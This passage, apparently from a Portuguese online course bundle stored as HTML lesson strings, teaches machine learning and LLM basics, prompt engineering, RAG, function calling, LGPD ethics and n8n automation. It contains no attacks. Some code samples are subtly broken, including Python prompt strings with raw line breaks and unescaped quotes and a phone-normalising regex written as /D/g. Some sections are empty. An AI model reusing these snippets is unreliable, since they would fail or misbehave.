<div class="tip">💡 Você não precisa de cálculo avançado para começar: frameworks escondem a matemática. Mas entender o loop forward-erro-backward-ajuste é o que separa quem usa IA de quem entende IA — e é esse entendimento que resolve quando o modelo parece mágico demais para ser verdade.</div>
<div class="tip">⚠ Nunca confie na acurácia de treino. Se o vendedor do modelo só mostra o desempenho nos dados que ele mesmo usou para treinar, ele está mostrando o gabarito decorado, não o aprendizado.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Treine um LinearRegression e um RandomForest com os mesmos dados e compare erro no treino versus num conjunto separado.</li>
<li>Implemente um neurônio ReLU em Python puro e explique, com suas palavras, o papel do bias e do peso.</li>
<li>Provoque overfitting reduzindo drasticamente os dados de treino e documente dois remédios aplicados.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>ML inverte o programa clássico: exemplos com respostas viram regras aprendidas.</li>
<li>Supervisionado prevê números ou categorias; não supervisionado agrupa; reforço aprende por recompensa.</li>
<li>Rede neural aprende ajustando pesos; ativação não-linear é o que permite padrões complexos.</li>
<li>Treino é forward, perda, backpropagation e gradiente descendo, repetido em escala.</li>
<li>Overfitting é decorar o treino; a única nota que conta é a de dados nunca vistos.</li>
<li>Dados, GPUs, Transformers e frameworks explicam a explosão recente da IA.</li>
</ul>`,
'ia-2': `<p><strong>Nesta aula, você vai aprender o motor da IA moderna: o que é um LLM que prevê o próximo token, como o mecanismo de atenção resolve contexto, o que são tokens e janelas de contexto, engenharia de prompt profissional em cinco movimentos, o problema estrutural da alucinação e quando usar prompt, RAG ou fine-tuning — culminando nos agentes autônomos.</strong></p>
<h2>O que é um LLM, sem misticismo</h2>

<h2>Attention: o mecanismo que resolve “banco”</h2>
<p>Considere: “O banco estava à margem do rio, então ela reservou uma mesa.” Que banco é esse? O Transformer usa <strong>atenção</strong>: “margem” e “rio” pesam sobre “banco” — e o paralelismo escala o treino.</p>
<pre># Intuição de atenção em pseudocódigo executável:
def atencao(tokens, pesos):
    resultado = {}
    for t in tokens:
        somas = {o: pesos.get((t, o), 0.0) for o in tokens}
        total = sum(somas.values()) or 1.0
        resultado[t] = {o: v / total for o, v in somas.items()}
    return resultado
print(atencao(["banco", "rio", "mesa"], {("banco", "rio"): 0.9}))</pre>
<h2>Tokens: a moeda invisível</h2>
<p>O modelo lê <strong>tokens</strong>, pedaços de texto (em português, 2 a 4 caracteres; “programação” vira cerca de três). Daí decorrem preço por milhão de tokens, janela de contexto (de 4K a 1M+ hoje) e custo maior do português frente ao inglês. Dimensione antes de chamar a API.</p>
<pre># Estimativa grosseira antes de chamar a API:
texto = "Relatorio trimestral de vendas da regiao sul do Brasil"
print("tokens aproximados:", len(texto) // 4)
print("tokens/dia:", 10000 * (500 + 300))</pre>
<h2>Engenharia de prompt: cinco movimentos profissionais</h2>
<ol>
<li><strong>Especifique:</strong> troque “escreva sobre finanças” por “três parágrafos sobre juros compostos para iniciantes de vinte anos, com um exemplo numérico”.</li>
<li><strong>Dê papel e contexto:</strong> “Você é um professor de matemática didático falando com alunos do ensino médio.”</li>
<li><strong>Fixe o formato de saída:</strong> “responda em JSON com as chaves titulo, resumo e acoes” — saída estruturada alimenta sistemas.</li>
<li><strong>Mostre exemplos (few-shot):</strong> um ou três pares entrada-saída ensinam o padrão melhor que um parágrafo de instruções.</li>
<li><strong>Peça raciocínio passo a passo:</strong> em tarefas de cálculo e decisão, decompor melhora a acurácia — quando o formato final importa, peça a conclusão no fim.</li>
</ol>
<pre># Prompt estruturado (modelo real de chamada via API):
prompt = (
  "Voce e um analista de suporte brasileiro.
"
  "Classifique o ticket e responda SOMENTE em JSON: "
  "{"categoria": "bug|duvida|elogio|reclamacao", "urgencia": 1-5, "resumo": "..."}
"
  "Exemplo: ticket='app fecha ao pagar' -&gt; "
  "{"categoria":"bug","urgencia":5,"resumo":"crash no checkout"}
"
  "Agora classifique: " + ticket
)
# Temperatura 0.1-0.3 para tarefa factual; 0.8+ só para ideação criativa</pre>
<h2>Alucinação: o bug que não é bug</h2>
<p>LLM prevê texto plausível, não verdade. Quando não sabe, ele <em>inventa com a mesma confiança</em> de quem sabe — cita artigo inexistente, inventa jurisprudência, troca uma data. Não é defeito de implementação; é consequência da tarefa de completar padrões. Mitigações sérias: <strong>RAG</strong> (documentos de referência no contexto), exigir citações verificáveis, validação humana em decisões críticas, temperatura baixa para o factual e testes de regressão com perguntas-armadilha. Regra de governança: <em>quanto maior o dano do erro, menor a autonomia da IA</em>.</p>
<pre># Temperatura: o dial entre determinismo e criatividade
# 0.0-0.3 factual: suporte, extração, classificação, código repetitivo
# 0.4-0.7 equilibrado: rascunhos, e-mails, explicações
# 0.8-1.2 criativo: brainstorm, nomes, ficção (mais risco de desvio)

resposta = cliente.chat.completions.create(
    model="modelo-exemplo",
    temperature=0.2,          # factual neste fluxo
    messages=[{"role": "user", "content": prompt}]
)
print(resposta.choices[0].message.content)</pre>
<h2>Prompt, RAG ou fine-tuning: escolher a ferramenta certa</h2>
<ul>
<li><strong>Prompt:</strong> muda só a pergunta. Grátis, imediato, suficiente para formatar e dar tom.</li>
<li><strong>RAG:</strong> injeta documentos externos atualizáveis no contexto. Ideal para bases de conhecimento que mudam.</li>
<li><strong>Fine-tuning:</strong> retreina o modelo com seus dados para estilo/tarefa específica. Caro, lento e raramente a primeira escolha.</li>
</ul>
<p>Prompt é instrução ao temporário; RAG é entregar a pasta certa; fine-tuning é treinar um funcionário próprio por meses. A maioria das empresas precisa dos dois primeiros.</p>
<h2>Agentes: LLM + ferramentas em loop</h2>
<p>Agente é um LLM em loop <strong>observar → pensar → agir → observar</strong> com ferramentas: planeja, chama, lê o resultado e corrige a rota. Exija escopo de ferramentas, teto de passos, logs e parada humana.</p>
<pre># Esqueleto de agente (pseudocódigo executável):
def agente(objetivo):
    historico = [objetivo]
    for passo in range(10):               # teto de passos: segurança
        decisao = llm_decide(historico)    # modelo escolhe a ação
        if decisao.tipo == "ferramenta":
            resultado = executar(decisao.nome, decisao.args)
            historico.append(resultado)    # observa e continua
        else:
            return decisao.texto           # resposta final
    return "Limite de passos atingido - revisao humana necessaria"</pre>
<div class="tip">💡 Prompt engineering é a habilidade de maior retorno imediato: não exige matemática, exige clareza de comunicação. E clareza é habilidade humana que a IA amplifica — quem escreve mal instrui mal.</div>
<div class="tip">⚠ Nunca tome resposta de LLM como fonte primária em decisão crítica (jurídica, médica, financeira). Exija citação, verifique o documento e mantenha humano no laço.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Reescreva um prompt vago em cinco movimentos (especificidade, papel, formato JSON, few-shot e temperatura adequada).</li>
<li>Teste o mesmo prompt factual com temperature 0.1 e 1.0 dez vezes e meça divergência e erros inventados.</li>
<li>Decida prompt, RAG ou fine-tuning para três cenários: FAQ que muda toda semana, tom de voz de marca e extração de campos de nota fiscal.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>LLM prevê o próximo token em escala massiva; disso emergem conversa, código e raciocínio superficial.</li>
<li>Atenção permite que cada token pese os demais e resolva contexto, como no “banco” do rio.</li>
<li>Tokens definem preço, janela de contexto e custo por idioma — dimensione antes de chamar a API.</li>
<li>Prompt profissional é específico, com papel, formato, exemplos e temperatura sob medida.</li>
<li>Alucinação é estrutural: mitigue com RAG, citações, validação humana e temperatura baixa no factual.</li>
<li>Agentes unem LLM a ferramentas em loop com teto de passos, logs e botão de parada.</li>
</ul>`,
'ia-3': `<p><strong>Nesta aula, você vai aprender a construir com IA de verdade: o stack moderno de APIs, modelos abertos, bancos vetoriais e frameworks, um chatbot RAG passo a passo com embeddings, automação com function calling, um pipeline de classificação de tickets, e as obrigações de ética, LGPD e carreira do AI Engineer.</strong></p>
<h2>O stack do construtor de IA moderno</h2>

<pre># APIs e modelos abertos: quando cada um entra
# API gerenciada:  qualidade máxima, sem infra, dados saem para o provedor
# Ollama local:    ollama run llama3.1  -> privacidade total, GPU/CPU suas
#                  útil para dados sensíveis e testes offline

# Vector DB: a "memoria por significado" do sistema
# pgvector: se voce ja usa PostgreSQL, comece por ele (menos uma infra)
# Pinecone/Weaviate: gerenciados, escala e busca híbrida prontas</pre>
<h2>Projeto 1: chatbot com seus documentos (RAG)</h2>
<p>RAG (Retrieval-Augmented Generation) resolve a alucinação injetando contexto real: documentos quebrados em <strong>chunks</strong>, convertidos em <strong>embeddings</strong> (vetores que representam significado) e guardados num banco vetorial. Na pergunta, o sistema busca os trechos mais similares e o LLM responde <em>apoiado neles</em>, podendo citar a fonte. As decisões que importam: tamanho do chunk (tipicamente 300-800 tokens com sobreposição), qualidade da busca (similaridade pura ou híbrida com BM25) e instrução de “se não estiver nos documentos, admita que não sabe”.</p>
<pre># RAG mínimo executável (bibliotecas reais):
from langchain_openai import OpenAIEmbeddings
from langchain_community.vectorstores import FAISS
from langchain.text_splitter import RecursiveCharacterTextSplitter
texto = open("manual-suporte.txt", encoding="utf-8").read()
pedacos = RecursiveCharacterTextSplitter(chunk_size=500, chunk_overlap=80).split_text(texto)
vetores = FAISS.from_texts(pedacos, OpenAIEmbeddings())
busca = vetores.similarity_search("como reseto minha senha?", k=3)
contexto = "\n---\n".join(p.page_content for p in busca)
prompt = "Responda usando SOMENTE o contexto:\n" + contexto</pre>
<ol>
<li><strong>Indexar:</strong> quebrar, embeddar e persistir os chunks com metadados (fonte, página, data).</li>
<li><strong>Recuperar:</strong> embedding da pergunta + top-k por similaridade (e, idealmente, reranking).</li>
<li><strong>Gerar:</strong> prompt com contexto, instrução de escopo e exigência de citação da fonte.</li>
<li><strong>Avaliar:</strong> conjunto de perguntas com respostas esperadas; meça se a fonte certa voltou no top-k.</li>
</ol>
<h2>Projeto 2: function calling — IA que executa</h2>
<p>Function calling transforma o LLM em <strong>orquestrador</strong>: você descreve as ferramentas; o modelo decide qual chamar; <strong>você executa</strong>, valida e registra. Permissão e limite de dano vivem no seu código, fora do modelo.</p>
<pre># Ferramentas descritas ao modelo (JSON Schema simplificado):
tools = [
  {"name": "consultar_clima",
   "params": {"cidade": "string"}},
  {"name": "agendar_reuniao",
   "params": {"participantes": ["string"], "inicio": "ISO8601"}},
]

# Fluxo real:
# 1) modelo responde: agendar_reuniao({participantes:["ana@empresa.com"], inicio:"2026-02-01T10:00"})
# 2) SEU codigo valida permissao, executa no calendario, grava log
# 3) resultado volta ao modelo: {"ok": True, "evento_id": "evt_123"}
# 4) modelo confirma ao usuario com os dados do retorno</pre>
<h2>Projeto 3: pipeline de classificação de tickets</h2>
<p>Classificação zero-shot substitui triagem manual: o modelo lê o texto, classifica categoria/urgência e o sistema roteia — com fila de baixa confiança e auditoria amostral.</p>
<pre># Pipeline conceitual de tickets:
def classificar_ticket(texto_cliente):
    prompt = (
      "Classifique: categoria em [bug, duvida, elogio, reclamacao]; "
      "urgencia 1-5; resuma em ate 12 palavras. Responda em JSON.
"
      "Ticket: " + texto_cliente
    )
    r = llm(prompt, temperature=0.1)
    # r = {"categoria": "bug", "urgencia": 5, "resumo": "checkout fecha ao pagar"}
    if r["urgencia"] &gt;= 4:
        enfileirar("suporte-nivel-2", r)
    else:
        enfileirar("suporte-geral", r)
    return r

# Auditoria: 5% dos tickets classificados vao para revisao humana semanal</pre>
<div class="tip">💡 Comece por um projeto que você usa todo dia: bot que responde com seus documentos, resumo de e-mails, classificação de mensagens. Portfólio demonstrável vale mais que certificado — o mercado de AI Engineer contrata quem integra, não só quem teoriza.</div>
<h2>Ética, privacidade e LGPD</h2>
<ul>
<li><strong>Viés:</strong> o modelo reflete os dados de treino; audite decisões sensíveis por grupo afetado.</li>
<li><strong>Privacidade:</strong> não envie PII ou dados de clientes a APIs públicas sem contrato de tratamento (DPA).</li>
<li><strong>Transparência:</strong> o usuário sabe que fala com IA? Declare, especialmente em atendimento.</li>
<li><strong>LGPD:</strong> dados pessoais em sistema com IA continuam sujeitos à lei — base legal, finalidade e direitos do titular.</li>
<li><strong>Registro:</strong> guarde prompts, respostas e decisões de ferramenta para auditoria e reprodução de erro.</li>
</ul>
<h2>Carreira: os cinco caminhos</h2>
<pre># AI Engineer:    integra LLMs em produtos (maior demanda atual)
# ML Engineer:    treina, empacota e opera modelos proprios em producao
# Data Scientist: analise, estatistica aplicada e modelos classicos
# AI Ops/Prompt:  otimiza prompts, pipelines, custos e avaliacoes
# Research:       matematica pesada, publicacoes (mestrado/doutorado)

# Trilha de portfolio: RAG de documentos proprios -&gt; function calling
# -&gt; pipeline avaliado com metricas publicas -&gt; deploy com logs e custos</pre>
<div class="tip">⚠ Dado de cliente em API sem DPA pode virar incidente de LGPD com nome e sobrenome. Se o dado é sensível, rode modelo local (Ollama) ou exija contrato antes do primeiro token.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Monte um RAG mínimo com dois documentos seus: indexe com FAISS/pgvector e crie dez perguntas de avaliação com fonte esperada.</li>
<li>Implemente function calling com duas ferramentas seguras (clima e agendamento fictício) validando argumentos no seu código.</li>
<li>Classifique 30 tickets sintéticos com o pipeline, revise 5% manualmente e calcule a taxa de acerto por categoria.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Construir com IA moderna é integrar APIs, modelos abertos, vetor DB e avaliação — não treinar do zero.</li>
<li>RAG indexa chunks com embeddings, recupera o relevante e gera resposta ancorada com citação.</li>
<li>Function calling dá execução ao modelo, mas validação, permissão e log ficam no seu código.</li>
<li>Classificação de tickets entrega ROI rápido quando tem fila de baixa confiança e auditoria.</li>
<li>LGPD, viés e transparência são requisitos de projeto, não rodapé jurídico.</li>
<li>AI Engineer é a carreira mais demandada: portfólio integrando IA vale mais que certificado.</li>
</ul>`,
'n8-1': `<p><strong>Nesta aula, você vai aprender os fundamentos da automação visual séria: o que é um workflow, por que o n8n venceu Zapier e Make no custo e na privacidade, como instalar com Docker, a anatomia de trigger, nós, conexões e expressões, e como desenhar seu primeiro fluxo de leads ponta a ponta.</strong></p>
<h2>O que é automação de workflow?</h2>

<h2>Por que n8n — e quando não usar</h2>
<pre># Comparacao honesta (2026):
# Zapier/Make: SaaS rapido de comecar, custo cresce por execucao,
#              dados trafegam pela infra do fornecedor
# n8n:         open source, self-hosted (custo fixo de servidor),
#              nos de codigo JS quando o visual nao basta,
#              dados ficam na SUA infra (bom para LGPD)
# Node-RED:    excelente para IoT/embedded, menos focado em negocio

# Regra pratica:
# - Poucas automacoes simples? SaaS resolve em minutos.
# - Volume, dados sensiveis ou custo previsivel? n8n self-hosted vence.</pre>
<h2>Instalação: Docker recomendado</h2>
<p>A forma profissional de subir n8n é <strong>Docker</strong>, com volume persistente para os dados. A interface fica em <code>http://localhost:5678</code>. Em produção, nada de rodar solto: compose com Postgres, HTTPS via Caddy ou Traefik, chave de criptografia guardada e backup do volume — detalhes da aula avançada. Para aprender, o container descartável basta e morre sem deixar rastro.</p>
<pre># n8n local com Docker (persistencia em volume nomeado):
docker run -d --name n8n -p 5678:5678   -v n8n_data:/home/node/.n8n   -e GENERIC_TIMEZONE=America/Sao_Paulo   docker.n8n.io/n8nio/n8n

docker logs -f n8n
# Abra http://localhost:5678 e crie o usuario dono da instancia

# Alternativa npm (desenvolvimento rapido):
# npm install -g n8n &amp;&amp; n8n</pre>
<h2>Anatomia: trigger, ações, itens e expressões</h2>
<p>Todo workflow começa num <strong>trigger</strong> (gatilho): uma chamada webhook de outro sistema, um horário no cron, um evento de aplicativo (novo e-mail, novo lead) ou um clique manual. Depois, nós de ação processam <strong>itens</strong>: cada execução carrega uma lista de objetos JSON, e cada nó pode transformar, filtrar ou multiplicar esses itens. As <strong>expressões</strong> são a cola dinâmica: <code>{{ $json.campo }}</code> busca o valor do item atual e o injeta no próximo nó. Quem domina expressões domina o n8n; quem só arrasta nós sem entender o item está desenhando, não automatizando.</p>
<pre># Gatilhos tipicos por situacao:
# Webhook      -&gt; outro sistema te chama (Stripe, formulario, ERP)
# Cron/Schedule-&gt; todo dia as 9h, toda segunda as 8h (relatorios)
# App trigger  -&gt; novo e-mail, nova mensagem, novo registro
# Manual       -&gt; botao de teste e operacao assistida

# item de entrada (o $json que circula):
# { "id": 42, "email": "ana@empresa.com", "valor": 1299.90, "itens": ["A","B"] }

# Expressoes que voce usa todo dia:
# {{ $json.email }}                    campo simples
# {{ $json.valor.toFixed(2) }}         formatacao numerica
# {{ $now.format('dd/MM/yyyy') }}      data dinâmica
# {{ $execution.id }}                  id unico p/ log e idempotencia</pre>
<h2>Conceitos-chave: branches, batches e erros</h2>
<ul>
<li><strong>Nó:</strong> uma unidade de trabalho (buscar, filtrar, enviar, calcular).</li>
<li><strong>IF / Switch:</strong> bifurcações — cada caminho executa regras diferentes.</li>
<li><strong>Split In Batches:</strong> processa de N em N itens (lotes), evitando estourar APIs.</li>
<li><strong>Merge:</strong> junta fluxos paralelos de volta num só.</li>
<li><strong>Set/Edit Fields:</strong> cria e renomeia campos antes de enviar a alguém.</li>
<li><strong>Error Trigger:</strong> nó especial que captura Any workflow que falhou, para alertar e registrar.</li>
</ul>
<pre># Desenho mental de um fluxo com branch:
# [Typeform gatilho]
#   -&gt; [IF email termina com @empresa.com?]
#        SIM -&gt; [HubSpot criar deal] -&gt; [Slack #vendas "lead corporate"]
#        NAO -&gt; [Newsletter inscrever] -&gt; [Send Email boas-vindas]
#   -&gt; [Google Sheets append linha de auditoria]  (sempre, nos dois caminhos)

# Split In Batches: lote de 50 em 50 para nao derrubar a API do CRM
# Merge: resultados dos dois caminhos voltam para o log unico</pre>
<h2>Seu primeiro workflow, desenhado por completo</h2>
<p>O exemplo clássico de lead captura quase tudo que importa: gatilho de formulário, regra de negócio (IF), dois destinos diferentes (CRM para e-mail corporativo, newsletter para pessoal) e uma trilha de auditoria em planilha. Antes de ligar qualquer coisa, desenhe no papel: entrada, decisão, ações de cada ramo e o registro final. Fluxo desenhado no papel se depura em minutos; fluxo montado no impulso se depura em horas de adivinhação.</p>
<pre># Especificacao do primeiro workflow (front-end comercial ficticio):
# Entrada:  nome, email, interesse, origem (Typeform webhook)
# Regra:    email corporativo? -&gt; HubSpot + Slack ; senao -&gt; newsletter
# Saida:    linha em Sheets: data | email | ramo | deal_id | status

# Teste manual antes de automatizar de verdade:
# 1) disparar o workflow com o botao Test (dados sinteticos)
# 2) conferir o JSON de saida de CADA no (icone de dados do n8n)
# 3) so entao ativar o gatilho e acompanhar a primeira execucao real</pre>
<div class="tip">💡 Comece automatizando a sua própria dor: backup de planilha, resumo de caixa de entrada, postagem programada. Automação que você usa todo dia é a que você aprende de verdade — e a primeira a virar portfólio.</div>
<div class="tip">⚠ Workflow sem log é caixa-preta. Sempre grave um registro (planilha, banco ou e-mail de auditoria) com id de execução, entrada e status — na primeira falha, isso vale ouro.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Suba o n8n via Docker com volume persistente e crie o usuário dono da instância.</li>
<li>Monte o fluxo de leads com IF corporativo/pessoal, Slack e planilha de auditoria usando dados sintéticos.</li>
<li>Alimente o fluxo com 5 leads mistos e confira item a item o JSON de saída de cada nó.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Workflow é linha de montagem de sistemas: trigger, nós, decisões e registro final.</li>
<li>n8n vence em custo previsível, self-hosting e privacidade; SaaS vence na simplicidade inicial.</li>
<li>Docker com volume é a instalação recomendada, com timezone configurada.</li>
<li>Itens JSON e expressões como $json.campo são a cola de todo fluxo.</li>
<li>IF, Split In Batches, Merge e Error Trigger são as peças estruturais do dia a dia.</li>
</ul>`,
'n8-2': `<p><strong>Nesta aula, você vai aprender as integrações que vendem: o nó HTTP Request como canivete suíço de APIs REST, webhooks recebidos e respondidos, o nó Code em JavaScript para transformar dados, resiliência com retry e idempotência, e os casos de uso com preço de mercado que transformam n8n em renda.</strong></p>
<h2>HTTP Request: qualquer API vira um nó</h2>
<p>APIs REST são o sistema circulatório dos negócios modernos, e o nó <strong>HTTP Request</strong> do n8n é o coração que bombeia: método, URL, cabeçalhos, autenticação e corpo. A resposta da API sai como <code>$json</code> para os nós seguintes. Os padrões que você repete: credencial pré-definida (token guardado no cofre do n8n, nunca em texto no fluxo), corpo JSON montado com expressões e tratamento de erro com retry. Quem domina esse nó conecta ERP, CRM, gateway de pagamento e qualquer serviço com documentação honesta.</p>
<pre># POST para API de pedidos (credencial "Minha API" salva no cofre):
# Method: POST
# URL: https://api.exemplo.com/v1/pedidos
# Header: Content-Type: application/json
# Body (JSON com expressoes):
# {
#   "customer": "{{ $json.email }}",
#   "total": {{ $json.price }},
#   "items": {{ JSON.stringify($json.items) }},
#   "origem": "n8n-automacao"
# }
# Saida: $json.id do pedido criado -&gt; proximo no usa esse id</pre>
<pre># Leitura paginada simples (conceito de loop com batches):
# Pagina 1: GET /clientes?page=1 -&gt; 100 itens + total_paginas=12
# Split In Batches (lote=1 pagina) -&gt; HTTP pagina seguinte
# Merge/Function de acumulo -&gt; quando pagina &gt; total: fim do loop
# Alternativa: expressao de URL dinamica {{ $json.next_page }}</pre>
<h2>Webhooks: os outros sistemas chamando você</h2>
<p>Webhook é o inverso da consulta: em vez de você perguntar, o sistema <em>avisa</em>. Pagamento aprovado no Stripe, formulário enviado, commit no GitHub — cada evento é um POST no seu nó Webhook. O fluxo completo tem dois tempos: <strong>receber</strong> (nó Webhook dispara) e <strong>responder</strong> (nó Respond to Webhook devolve 200, um corpo ou um redirect). O exemplo que paga boleto: Stripe “payment succeeded” entra, n8n atualiza o pedido no ERP, emite a nota e envia o comprovante — sem humano no caminho.</p>
<pre># Webhook de pagamento (design completo):
# 1) No Stripe: destino = https://n8n.empresa.com/webhook/stripe-pagamentos
#    Eventos assinados: payment_intent.succeeded, charge.refunded
# 2) No n8n: validar assinatura (header stripe-signature) ANTES de processar
# 3) Idempotencia: se evento_id ja existe no banco -&gt; responder 200 e parar
# 4) Processar: ERP atualiza pedido -&gt; NF-e -&gt; e-mail comprovante
# 5) Respond to Webhook: 200 {"recebido": true} (rapido, sem esperar o ERP)</pre>
<h2>Nó Code: JavaScript dentro do fluxo</h2>
<p>Quando o visual não basta, o nó <strong>Code</strong> executa JavaScript sobre os itens de entrada. Usos clássicos: agrupar, somar, deduplicar, normalizar formatos e montar o objeto exato que a API seguinte espera. Regra de ouro: entrada é <code>$input.all()</code>, saída é uma lista de objetos <code>{ json: {...} }</code>. Mantenha cada nó Code pequeno e com um propósito — código gigante no meio do fluxo vira um segundo sistema dentro do sistema.</p>
<pre># Agrupar pedidos por status (no Code, modo Run Once for All Items):
const pedidos = $input.all().map((item) =&gt; item.json);
const resumo = pedidos.reduce((acc, p) =&gt; {
  acc[p.status] = (acc[p.status] || 0) + 1;
  return acc;
}, {});
return [{ json: { total: pedidos.length, por_status: resumo } }];

# Normalizar telefones brasileiros para formato internacional:
return $input.all().map((item) =&gt; {
  const d = item.json;
  const tel = String(d.telefone || "").replace(/D/g, "");
  return { json: { ...d, telefone_e164: "+55" + tel } };
});</pre>
<h2>Resiliência: retry, continue on fail e idempotência</h2>

<pre># Checklist de resiliencia por no critico:
# [ ] Retry automatico: 3 tentativas, espera crescente (1s, 5s, 15s)
# [ ] Timeout definido (ex.: 30s); sem timeout, o fluxo trava para sempre
# [ ] Continue on fail em nos de lote; erro registrado por item
# [ ] Error Trigger -&gt; Slack #alertas + linha em log com id da execucao

# Idempotencia minima (webhooks):
# entrada: evento_id = "evt_9f31..."
# antes de agir: SELECT 1 FROM eventos_processados WHERE evento_id = $1
# se existe: responder 200 e encerrar; se nao: processar e gravar o id</pre>
<h2>Casos de uso que pagam — e os preços de 2026</h2>
<ul>
<li><strong>Lead → CRM → WhatsApp automático:</strong> o clássico das agências; ROI visível em minutos.</li>
<li><strong>E-mail → classificação → pasta + tarefa:</strong> escritórios e clínicas pagam pela ordem recuperada.</li>
<li><strong>E-commerce:</strong> pedido → estoque → logística → nota fiscal, ponta a ponta.</li>
<li><strong>Scraping monitorado → alerta Slack:</strong> preço do concorrente mudou, time inteiro sabe em segundos.</li>
<li><strong>Relatório semanal automático:</strong> banco → PDF → e-mail da diretoria, toda sexta às 8h.</li>
</ul>
<pre># Referencia de precificacao (freelancer BR, 2026):
# Workflow simples (form -&gt; CRM -&gt; e-mail):        R$ 300 - 800
# Integracao multi-sistema com webhooks e erros:  R$ 1.500 - 5.000
# Manutencao mensal por cliente:                  R$ 200 - 1.000/mes
# Segredo do negocio: o MESMO desenho, adaptado,
# vende para 10 negocios parecidos = receita recorrente</pre>
<div class="tip">💡 Automação é a porta de entrada mais lucrativa do freelance técnico: pouca concorrência, ROI visível pro cliente na primeira semana e cada projeto vira mais um no portfólio.</div>
<div class="tip">⚠ Webhook sem validação de assinatura é porta aberta: qualquer um pode disparar seu fluxo com dados falsos. Valide a assinatura do provedor (Stripe, GitHub) antes de processar qualquer coisa.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Conecte um nó HTTP Request a uma API pública de teste (JSONPlaceholder) e monte o corpo com expressões do item anterior.</li>
<li>Crie um webhook de entrada com Respond to Webhook e um registro de idempotência por evento_id.</li>
<li>Escreva um nó Code que agrupe itens por status e outro que normalize telefones, ambos com entrada sintética.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>HTTP Request com credencial de cofre transforma qualquer API REST num nó do fluxo.</li>
<li>Webhooks invertem o fluxo: outro sistema dispara, você processa e responde rápido.</li>
<li>Nó Code resolve transformações que o visual não alcança, em unidades pequenas e claras.</li>
<li>Retry, continue on fail, Error Trigger e idempotência são o kit de resiliência mínimo.</li>
<li>Lead-CRM-WhatsApp, e-commerce e relatórios vendem porque o ROI aparece em dias.</li>
</ul>`,
'n8-3': `<p><strong>Nesta aula, você vai aprender a levar o n8n a produção: nós de IA e agentes com vector store, sub-workflows e organização profissional, Docker Compose com Postgres, Caddy e chave de criptografia, filas com Redis para alto volume, integração com código próprio e um roadmap de quatro semanas até o primeiro cliente pagante.</strong></p>
<h2>AI nodes: o n8n encontra a inteligência artificial</h2>

<pre># Workflow de IA completo (sem codigo):
# [Webhook /chat]
#   -&gt; [AI Agent]
#        ferramentas: Vector Store Search (docs da empresa, k=4)
#                    HTTP Request (status do pedido por ID)
#   -&gt; [IF agente sinalizou duvida?]
#        SIM -&gt; [Slack #suporte-humano com a conversa]
#        NAO -&gt; [Respond to Webhook com a resposta e as fontes]

# Instrucao do agente (system prompt):
# "Responda usando as ferramentas. Se o documento nao tiver a resposta,
#  diga que nao sabe e escale para humano. Nunca invente prazos ou precos."</pre>
<h2>Sub-workflows e organização profissional</h2>
<p>Produção exige arquitetura, não espaguete. O nó <strong>Execute Workflow</strong> permite reutilizar lógica: um sub-workflow “CRM - Criar Lead” serve a dez fluxos diferentes, e corrigir ali corrige todos. Convenções que salvam manutenção: nomes no padrão <em>Sistema - Ação</em>, <strong>sticky notes</strong> documentando cada seção, histórico nativo de versões do n8n, variáveis de ambiente por ambiente (dev/homolog/produção) e credenciais separadas por contexto. Fluxo bem organizado é aquele que seu eu de daqui a seis meses entende em dois minutos.</p>
<pre># Convencoes nomeadas (padrao de equipe):
# "CRM - Criar Lead"          (sub-workflow reutilizavel)
# "Comercial - Alerta Slack"  (notificacao)
# "Financeiro - Sincronizar Faturas" (rotina cron)

# Variaveis por ambiente (.env fora do fluxo):
# N8N_ENV=producao
# API_URL=https://api.empresa.com
# SLACK_ALERT_CHANNEL=#alertas-producao

# Estrutura de pastas/colecoes por dominio: Comercial | Financeiro | Suporte | TI</pre>
<h2>Produção séria: VPS, Docker Compose e Postgres</h2>
<p>Um n8n de verdade mora numa VPS (R$ 20-40/mês bastam para começar) com <strong>Docker Compose</strong>, HTTPS automático via Caddy, <strong>Postgres como banco</strong> (o SQLite embutido perde execuções em falha e não escala) e a <strong>N8N_ENCRYPTION_KEY</strong> guardada como segredo sagrado — ela criptografa todas as credenciais dos nós; perdê-la significa recriar credencial por credencial. Backups do volume e do Postgres, endpoint de saúde monitorado e modo de execuções enxuto (“save success only” em produção) completam o kit.</p>
<pre># docker-compose.yml enxuto de producao (trecho essencial):
# services:
#   n8n:
#     image: docker.n8n.io/n8nio/n8n
#     environment:
#       - N8N_ENCRYPTION_KEY=\${N8N_ENCRYPTION_KEY}
#       - DB_TYPE=postgresdb
#       - DB_POSTGRESDB_HOST=db
#       - GENERIC_TIMEZONE=America/Sao_Paulo
#     depends_on: [db]
#   db:
#     image: postgres:16
#     volumes: [pgdata:/var/lib/postgresql/data]
#   caddy:
#     image: caddy:2
#     ports: ["443:443"]
#     volumes: [./Caddyfile:/etc/caddy/Caddyfile]

# Caddyfile (HTTPS automatico):
# n8n.empresa.com {
#   reverse_proxy n8n:5678
# }</pre>
<pre># Rotina de backup e saude (cron na VPS):
# pg_dump do Postgres + tar do volume, copias fora do servidor
0 3 * * * pg_dump n8n &gt; /backup/n8n-$(date +%F).sql
0 4 * * * curl -fsS https://n8n.empresa.com/healthz &gt;/dev/null || echo "n8n fora" | mail ops@empresa.com

# Nunca: chave de criptografia no repositorio, no .env versionado
# ou em print de tela. Perdeu a chave = perdeu as credenciais.</pre>
<h2>Escalando: modo fila com Redis</h2>
<p>Acima de mil execuções por dia, um único processo vira gargalo e um workflow longo trava os outros. O n8n resolve com <strong>modo queue</strong>: um processo principal recebe webhooks, o <strong>Redis</strong> guarda a fila e <strong>workers</strong> horizontais executam em paralelo. Some ao desenho o <em>webhook batching</em> no destino (agrupar envios) e veja o volume virar problema resolvido. Ainda assim, meça antes de escalar: a maioria das operações vive bem com um worker bem dimensionado.</p>
<pre># Topologia de escala (conceitual):
# [Internet] -&gt; [n8n main: recebe webhooks, agenda]
#                    |
#                    v
#                 [Redis: fila de execucoes]
#                    |
#         +----------+----------+
#         v                     v
#   [worker-1]            [worker-2]   (escala horizontal)
#                              /
#          v                   v
#        [Postgres compartilhado]

# Sobrescrita tipica no Compose:
# EXECUTIONS_MODE=queue
# QUEUE_BULL_REDIS_HOST=redis
